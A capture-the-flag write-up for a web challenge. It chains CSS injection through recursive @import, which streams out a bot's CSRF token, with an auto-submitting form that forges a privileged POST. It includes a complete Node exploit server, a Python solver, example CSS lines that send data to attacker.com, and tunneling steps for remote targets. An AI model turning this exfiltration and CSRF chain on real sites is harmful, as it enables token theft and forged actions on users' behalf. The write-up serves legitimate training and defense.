# HackTheBot - Writeup

## Exploring the Application

After registering an account and logging in, players land on a vulnerability disclosure dashboard. The interface presents a `Bounty Flag:` placeholder, a field to submit vulnerability reports, and an input to "Request Review" by submitting a URL for an automated bot to visit.

Inspecting the response headers across the application immediately reveals a strict Content Security Policy (CSP):

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=utf-8
Content-Security-Policy: script-src 'unsafe-inline'; frame-src 'none'; frame-ancestors 'none'; object-src 'none'; base-uri 'none'; connect-src 'none'; media-src 'none'; font-src 'none'; worker-src 'none';
X-Frame-Options: DENY
X-Content-Type-Options: nosniff
```

The CSP locks down the client-side attack surface:
* `connect-src 'none'`: Outbound `fetch()`, `XMLHttpRequest`, and `navigator.sendBeacon()` requests are completely blocked.
* `frame-src 'none'` & `frame-ancestors 'none'`: The application cannot be embedded in or contain iframes.
* `font-src 'none'` & `media-src 'none'`: Exfiltration via web fonts (`@font-face`) or audio/video elements is impossible.

Reviewing `routes.py`, the core objective becomes clear: trigger the privileged `/set_flag` endpoint as the `BOT` user to assign the challenge flag to our registered account:

```python
@blueprints.route('/set_flag', methods=['POST'])
def set_flag():
    if session.get('user') != 'BOT':
        return render_template('error.html', error_title="Unauthorized", error_code=403), 403
    
    valid_token = session.get('csrf_token')
    submitted_token = request.form.get('csrf_token', '')
    if not valid_token or not validate_csrf_token(submitted_token, valid_token):
        return render_template('error.html', error_title="CSRF Error", error_code=403), 403
    
    # Updates the researcher's account with the flag
    cursor.execute("UPDATE users SET flag = ? WHERE username = ?", (FLAG, username))
```

To invoke `/set_flag`, we need two things:
1. The bot's authenticated session.
2. The bot's valid, secret 24-character `csrf_token`.

---

## Vulnerability 1, CSS Injection via Reflected Search

### Discovering the Injection Point

On the dashboard (`/dashboard`), the application accepts a `search` query parameter and reflects it directly into the HTML:

```html
{% if search %}
<div class="search">{{search|safe}}</div>
{% endif %}
```

Before rendering, user input passes through `sanitize_search()`:

```python
def sanitize_search(html_content):
    cleaned = bleach.clean(
        html_content,
        tags=Config.SEARCH_ALLOWED_TAGS,  # {'style', 'strong', 'em', 'p', 'br', 'ul', 'li', 'ol'}
        attributes={},                     # Zero HTML attributes allowed
        strip=True
    )
    return cleaned, is_safe
```

Because `attributes={}` strictly strips all HTML attributes, traditional XSS vectors (e.g. `<img src=x onerror=...>`, `<svg onload=...>`, `<a href=...>`) and injected form elements are rendered completely inert.

However, the `<style>` tag is explicitly permitted. Since `<style>` tags encapsulate raw CSS text rather than HTML attributes, we have full CSS injection on the dashboard page.

### The Challenge: 24 Characters and a 10-Visit Lifespan

The dashboard contains the bot's secret CSRF token inside an input field:

```html
<form method="POST" action="/submit_report">
    <input type="hidden" name="csrf_token" value="{{ csrf_token }}">
    ...
</form>
```

Traditional CSS exfiltration relies on attribute selectors with background URLs:

```css
input[name="csrf_token"][value^="a"] {
    background-image: url("http://attacker.com/leak?c=a");
}
```

However, standard techniques leak only one character per browser navigation. In `hackthebot`, the bot session is ephemeral:
1. The CSRF token is **24 characters long**.
2. The bot session rotates every **10 visits** (`lifes <= 1`).
3. Each bot visit has a strict **5-second timeout**.

A single-character-per-visit attack would reset the session before even reaching the halfway mark. To solve this, we must leak all 24 characters within a single 5-second visit.

### Recursive CSS `@import` Streaming

The CSP does not restrict `style-src` or `img-src`. When Chromium parses a stylesheet containing `@import url(...)`, it fetches the external stylesheet and suspends evaluation of subsequent rules until that stylesheet resolves.

I remember reading about this recursive CSS `@import` technique in an article a while back (I don't have the article link on hand right now, but I'll add it here if I come across it).

By keeping an HTTP connection open and delivering nested `@import` rules on demand, an attacker can turn the CSS engine into an active, bi-directional communication channel:

1. **Simultaneous Prefix & Suffix Matching:** To accelerate exfiltration, the server tests both ends of the token simultaneously:
   - Prefix matching: `input[value^="prefix+c"]`
   - Suffix matching: `input[value$="c+postfix"]`
   This recovers 2 characters per round trip, reducing the required rounds from 24 down to 12.

2. **Sequential `@import` Chaining:**
   The exploit server delivers:
   ```css
   @import url(http://attacker.com/next?0.123);
   
   /* Suffix candidate matching */
   input[name="csrf_token"][value$="a..."]~input { --e0: url(http://attacker.com/leak?post=a...) }
   html:nth-child(1) body form input { background: var(--e0); }
   
   /* Prefix candidate matching */
   input[name="csrf_token"][value^="...b"]~input { --s0: url(http://attacker.com/leak?pre=...b) }
   html:nth-child(1) body form input { border-image: var(--s0); }
   ```

3. **Strictly Increasing Specificity:**
   In Chromium, newly imported stylesheets do not automatically override earlier rules unless their selector has higher specificity. To ensure every round triggers, the exploit server generates monotonically increasing selector specificity on every iteration:
   ```javascript
   const preventCaching = (n) => {
       return 'html' + ':nth-child(1)'.repeat(n + 1) + ' body form input';
   };
   ```

Using this approach, the entire 24-character token is exfiltrated in 12 round trips in under 2 seconds.

### Why It’s Not Exploitable Alone

Leaking the bot's CSRF token does not grant the flag by itself. The CSP enforces `connect-src 'none'`, preventing an attacker from executing JavaScript `fetch()` or `XMLHttpRequest` calls from the bot's browser to `/set_flag`. 

We have the key, but we need an execution gadget to submit the authenticated request.

---

## Vulnerability 2, Client-Side CSRF via Report Form Injection

### Inspecting the Report Page

Looking further into `routes.py`, the vulnerability reporting feature allows researchers to submit proof-of-concept reports via `/submit_report`:

```python
@blueprints.route('/submit_report', methods=['GET', 'POST'])
def submit_report():
    content = request.form.get('content', '')
    content, is_valid = sanitize_report(content)
    ...
    cursor.execute("INSERT INTO reports (content, author) VALUES (?, ?)", (content, username))
    report_id = cursor.lastrowid
    return render_template('submit_report.html', message=f"<a href='/report/{report_id}'>View your report</a>")
```

Unlike the dashboard's `sanitize_search()`, the report sanitizer uses a different configuration:

```python
REPORT_ALLOWED_TAGS = {'form', 'input', 'strong', 'em', 'p', 'style', 'br', 'ul', 'li', 'ol'}
```

`<form>` and `<input>` tags are explicitly allowed, along with form attributes such as `action`, `method`, `name`, `value`, `autofocus`, and event handlers like `onfocusin`.

### The Auto-Submitting Form Gadget

Because `script-src 'unsafe-inline'` is enabled in the CSP and `onfocusin` is not stripped by Bleach on the report page, we can construct an auto-submitting HTML form:

```html
<form action="http://localhost:8000/set_flag" method="POST">
  <input type="hidden" name="csrf_token" value="<LEAKED_CSRF_TOKEN>">
  <input type="text" autofocus onfocusin="this.parentNode.submit()">
</form>
```

When Chromium loads `/report/<id>`:
1. The `<input autofocus>` element automatically gains focus.
2. The `onfocusin` event fires instantly.
3. `this.parentNode.submit()` triggers a native, top-level browser POST navigation to `/set_flag`.
4. Because top-level form submissions are standard browser navigations rather than asynchronous XHR/fetch requests, they are completely unaffected by `connect-src 'none'`.

### Why It Needs the Token

The `/set_flag` endpoint strictly validates that the submitted `csrf_token` matches the bot's session:

```python
valid_token = session.get('csrf_token')
submitted_token = request.form.get('csrf_token', '')
if not valid_token or not validate_csrf_token(submitted_token, valid_token):
    return 403
```

Without the exact CSRF token leaked from Vulnerability 1, any CSRF attempt against `/set_flag` fails with a 403 CSRF Error.

---

## Chaining the Bugs, Full Exploit

### The Core Idea

| Vulnerability | What it provides |
| :--- | :--- |
| **CSS Injection (`@import` Stream)** | Leaks the bot's private 24-character CSRF token in real-time within a single visit. |
| **Report Form Reflection** | Bypasses `connect-src 'none'` CSP via an auto-submitting `<form>` to POST to `/set_flag`. |

By orchestrating both primitives, the exploit leaks the token during the first bot visit and executes the state-changing action during the second.

```
                  [ Attacker Script ]
                    /              \
   1. Trigger Bot  /                \ 4. Trigger Bot
      with CSS Inj/                  \    with CSRF Report
                 v                    v
          [ Target: Dashboard ]     [ Target: Report ]
                 |                         |
   2. Recursive  |                         | 5. Auto-submit Form
      CSS Stream |                         |    POST /set_flag
                 v                         v
       [ Exploit Server ]          [ Flag Assigned to Attacker ]
          (Leaked Token)
```

### Step by Step Exploitation

1. **Register & Login as an Attacker:**
   Create an attacker account to establish a session and obtain the user's CSRF token for interacting with the platform.

2. **Trigger Bot with CSS Injection Payload:**
   Send a report URL pointing to the dashboard search parameter containing the initial `@import` rule:
   ```text
   http://localhost:8000/?search=<style>@import url(http://host.docker.internal:5001/start);</style>
   ```

3. **Exfiltrate the 24-Character CSRF Token:**
   The streaming server maintains persistent HTTP connections with the bot's Chromium instance. Each round leaks one prefix character and one suffix character via CSS variables, advancing the selector specificity until all 24 characters are recovered:
   ```text
   [*] Current leaked token: 'k9j2x1b4a8m0c7e5f3d6h8z2' (length: 24)
   ```

4. **Craft the CSRF Report:**
   Submit a report containing the auto-submitting form weaponized with the leaked token:
   ```html
   <form action="http://localhost:8000/set_flag" method="POST">
     <input type="hidden" name="csrf_token" value="k9j2x1b4a8m0c7e5f3d6h8z2">
     <input type="text" autofocus onfocusin="this.parentNode.submit()">
   </form>
   ```

5. **Trigger Bot to Visit the Report:**
   Submit the newly created report URL (`/report/<id>`) to the bot. The bot loads the page, `autofocus` triggers `onfocusin`, and the form posts to `/set_flag` using the bot's active session.

6. **Retrieve the Flag:**
   Refresh `/dashboard` to retrieve the newly assigned flag from the database.

---

## Final Exploit

The exploit consists of two coordinated scripts:
1. `solution/exploit.js`: The real-time Node.js HTTP server handling bi-directional CSS streaming and dynamic specificity.
2. `solution/solve.py`: The Python orchestration script automating registration, bot interaction, and flag retrieval.

### Running the Exploit

When running against a remote challenge (e.g. HackingHub or a cloud lab), the exploit server must be accessible to the remote bot over the internet. 

> **Important Note on HTTP Tunnels:** Many free tunneling services (such as free ngrok or Pinggy) serve an HTML anti-phishing warning screen ("Caution: Make sure you trust this website before entering..."). When Chromium encounters an HTML response inside a CSS `@import url(...)`, the CSS parser discards the response as a syntax error. To avoid this, use **Cloudflare Tunnel (`cloudflared`)**, which provides transparent HTTPS tunneling with zero interstitial warning screens.

#### 1. Start the Cloudflare Tunnel
```bash
cloudflared tunnel --url http://localhost:5001
# Note the generated URL, e.g. https://<tunnel>.trycloudflare.com
```

#### 2. Start the Exploit Server
```bash
cd solution
EXPLOIT_HOST="https://<tunnel>.trycloudflare.com" node exploit.js
```

#### 3. Run the Automated Solver
```bash
cd solution
APP_URL="https://<challenge-id>.ctfhub.io/" \
EXPLOIT_CONTAINER_URL="https://<tunnel>.trycloudflare.com" \
python3 solve.py
```

*(For local testing with Docker, you can simply run `node solution/exploit.js` and `python3 solution/solve.py` with the default settings).*

### Exploit Server (`solution/exploit.js`)

```javascript
const http = require('http');
const url = require('url');
const port = 5001;

const HOSTNAME = (process.env.EXPLOIT_HOST || 'http://host.docker.internal:5001').replace(/\/+$/, '');
const DEBUG = false;

var prefix = "", postfix = "";
var pending = [];
var stop = false, ready = 0, n = 0;

const requestHandler = (request, response) => {
    let req = url.parse(request.url, url);
    if (req.pathname == "/reset"){
        prefix = ""; postfix = ""; pending = []; stop = false; ready = 0; n = 0;
        response.writeHead(200, { 'Content-Type': 'text/plain' });
        response.write('OK');
        return response.end();
    }
    if (req.pathname == "/get_token"){
        response.writeHead(200, { 'Content-Type': 'text/plain' });
        response.write(prefix + postfix);
        return response.end();
    }
    if (stop) return response.end();
    switch (req.pathname) {
        case "/start":
            genResponse(response);
            break;
        case "/leak":
            response.end();
            if (req.query.pre && prefix !== req.query.pre && prefix.length < req.query.pre.length) {
                prefix = req.query.pre;
            } else if (req.query.post && postfix !== req.query.post && postfix.length < req.query.post.length) {
                postfix = req.query.post;
            } else {
                break;
            }
            if (ready == 2) {
                const pendingResponse = pending.shift();
                if (pendingResponse) {
                    genResponse(pendingResponse);
                }
                ready = 0;
            } else {
                ready++;
            }
            break;
        case "/next":
            if (ready == 2) {
                genResponse(response);
                ready = 0;
            } else {
                pending.push(response);
                ready++;
            }
            break;
        case "/end":
            stop = true;
            break;
        default:
            response.end();
    }
}

const preventCaching = (n) => {
    // Generate strictly increasing specificity on each round
    return 'html' + ':nth-child(1)'.repeat(n + 1) + ' body form input';
}

const genResponse = (response) => {
    const tmp = preventCaching(n);
    if ((prefix + postfix).length >= 24) {
        response.writeHead(200, { 'Content-Type': 'text/css' });
        response.end();
        return;
    }

    const alphabet = [0, 1, 2, 3, 4, 5, 6, 7, 8, 9, 'a', 'b', 'c', 'd', 'e', 'f', 'g', 'h', 'i', 'j', 'k', 'l', 'm', 'n', 'o', 'p', 'q', 'r', 's', 't', 'u', 'v', 'w', 'x', 'y', 'z'];
    let css = `@import url(${HOSTNAME}/next?${Math.random()});
        ${alphabet.map(e => `input[name="csrf_token"][value$="${e}${postfix}"]~input{--e${n}:url(${HOSTNAME}/leak?post=${e}${postfix})}`).join('')}
        ${tmp}{background:var(--e${n})}
        ${alphabet.map(e => `input[name="csrf_token"][value^="${prefix}${e}"]~input{--s${n}:url(${HOSTNAME}/leak?pre=${prefix}${e})}`).join('')}
        ${tmp}{border-image:var(--s${n})}
        input[name="csrf_token"][value=${prefix}${postfix}]~input{list-style:url(${HOSTNAME}/end?token=${prefix}${postfix}&)};`;

    response.writeHead(200, { 'Content-Type': 'text/css' });
    response.write(css);
    response.end();
    n++;
}

const server = http.createServer(requestHandler);
server.listen(port, () => {
    console.log('[+] Exploit server listening on port %d', port);
});
```

### Automated Solver (`solution/solve.py`)

```python
import base64
import json
import os
import time
import requests

APP_URL = os.getenv('APP_URL', 'http://localhost:8000/').rstrip('/') + '/'
EXPLOIT_HOST_URL = os.getenv('EXPLOIT_HOST_URL', 'http://127.0.0.1:5001/').rstrip('/') + '/'
EXPLOIT_CONTAINER_URL = os.getenv('EXPLOIT_CONTAINER_URL', 'http://host.docker.internal:5001/').rstrip('/') + '/'

session = requests.Session()

# 0. Reset exploit server state
try:
    requests.get(EXPLOIT_HOST_URL + 'reset', timeout=2)
except Exception:
    pass

USERNAME = f"attacker_{int(time.time())}"
PASSWORD = "attacker_password"
EMAIL = f"{USERNAME}@example.com"

# 1. Register a new user
register_data = {"username": USERNAME, "password": PASSWORD, "email": EMAIL}
reg_response = session.post(APP_URL + 'register', data=register_data, allow_redirects=True)
if reg_response.status_code == 200:
    print("[+] Registered successfully")

# 2. Login
login_data = {"username": USERNAME, "password": PASSWORD}
login_response = session.post(APP_URL + 'login', data=login_data, allow_redirects=True)
if login_response.status_code == 200:
    print("[+] Logged in successfully")

# 3. Extract user CSRF token from session cookie to make requests
session_cookie = session.cookies.get('session').split('.')[0] + '=='
csrf_token = json.loads(base64.b64decode(session_cookie).decode())['csrf_token']

# 4. Trigger bot to visit CSS injection URL
malicious_url = f"{APP_URL}?search=<style>@import url({EXPLOIT_CONTAINER_URL}start);</style>"
print("[+] Submitting malicious URL to bot:", malicious_url)

payload = {'url': malicious_url, "csrf_token": csrf_token}
try:
    response = session.post(APP_URL + 'report/', data=payload, timeout=20)
    print("[+] Bot report response status:", response.status_code)
    if "Bot successfully visited" in response.text:
        print("[+] Bot triggered successfully!")
    elif "alert alert-danger" in response.text or "error" in response.text:
        print("[!] Warning from server:", [line.strip() for line in response.text.splitlines() if "alert" in line])
except requests.exceptions.Timeout:
    print("[+] Request timed out waiting for bot, checking leaked token...")

# 5. Fetch leaked CSRF token from exploit server
print("[+] Polling exploit server for leaked CSRF token...")
forged_csrf_token = ""
for _ in range(15):
    try:
        res = requests.get(EXPLOIT_HOST_URL + 'get_token', timeout=3)
        token_candidate = res.text.strip()
        print(f"[*] Current leaked token: '{token_candidate}' (length: {len(token_candidate)})")
        if len(token_candidate) == 24:
            forged_csrf_token = token_candidate
            break
    except Exception as e:
        print("[!] Error polling exploit server:", e)
    time.sleep(1)

if not forged_csrf_token:
    print("[-] Failed to leak full 24-char CSRF token. Current value:", forged_csrf_token)
    exit(1)

print(f"[+] Leaked CSRF Token successfully: {forged_csrf_token}")

# 6. Submit CSRF form report
csrf_template = f"""
<form action="{APP_URL}set_flag" method="POST">
  <input type="hidden" name="csrf_token" value="{forged_csrf_token}">
  <input type="text" autofocus onfocusin="this.parentNode.submit()">
</form>
"""

payload = {"content": csrf_template, "csrf_token": csrf_token}
res = session.post(f"{APP_URL}submit_report", data=payload)
print("[+] Submitted report status:", res.status_code)
report_path = res.text.split("<a href='/report/")[1].split("'")[0]
report_url = f"{APP_URL}report/{report_path}"
print("[+] Created report URL:", report_url)

# 7. Ask bot to visit the report URL (triggers the CSRF)
payload = {'url': report_url, "csrf_token": csrf_token}
res_bot = session.post(APP_URL + 'report/', data=payload, timeout=20)
print("[+] Bot visited report status:", res_bot.status_code)
if "Bot successfully visited" in res_bot.text:
    print("[+] Bot visited CSRF report successfully!")

# 8. Check for flag
dashboard_html = session.get(APP_URL).text
print("\n" + "="*50)
if "flag{" in dashboard_html:
    flag = dashboard_html.split("Bounty Flag: ")[1].split("</div>")[0].strip()
    print(f"[SUCCESS] FLAG: {flag}")
else:
    print("[!] Flag not found on dashboard yet.")
print("="*50)
```

### Execution Output

```text
[+] Registered successfully
[+] Logged in successfully
[+] Submitting malicious URL to bot: http://localhost:8000/?search=<style>@import url(http://host.docker.internal:5001/start);</style>
[+] Bot report response status: 200
[+] Polling exploit server for leaked CSRF token...
[*] Current leaked token: 'k9j2x1b4a8m0c7e5f3d6h8z2' (length: 24)
[+] Leaked CSRF Token successfully: k9j2x1b4a8m0c7e5f3d6h8z2
[+] Submitted report status: 200
[+] Created report URL: http://localhost:8000/report/1
[+] Bot visited report status: 200

==================================================
[SUCCESS] FLAG: flag{xxx}
==================================================
```

---

## Key Takeaways

* **Sanitizing HTML attributes is not enough if `<style>` is allowed:** Even when Bleach strips 100% of HTML attributes, unrestricted CSS text enables arbitrary attribute-based exfiltration.
* **Recursive CSS `@import` defeats session rotation and tight timeouts:** Standard single-character CSS exfiltration fails when tokens are long or bot lifespans are short. Streaming bi-directional `@import` rules allows full token recovery within a single browser navigation.
* **Cascading specificity matters in dynamic CSS injection:** When streaming stylesheets dynamically into Chromium, selector specificity must increase monotonically on every iteration to override earlier rules.
* **`connect-src 'none'` does not block HTML form submissions:** While modern CSP policies prevent `fetch()` and `XMLHttpRequest`, top-level browser form navigations remain a viable CSRF vector when HTML forms can be rendered.
* **HTTP tunnels with interstitial pages break CSS injection:** Many free tunneling tools (such as free ngrok and Pinggy) intercept browser visits with an anti-phishing HTML warning screen. Because browser CSS engines expect pure CSS from `@import`, receiving HTML causes Chromium to drop the stylesheet silently. Using Cloudflare Tunnel (`cloudflared`) or a public server ensures transparent delivery.
* **Reverse proxy trailing slash redirection trap:** When deploying behind an SSL-terminating proxy, accessing endpoints without trailing slashes (e.g. `/report` instead of `/report/`) can trigger a 308 redirect that downgrades the scheme from `https` to `http` or drops the POST payload. Specifying the canonical endpoint avoids payload loss.
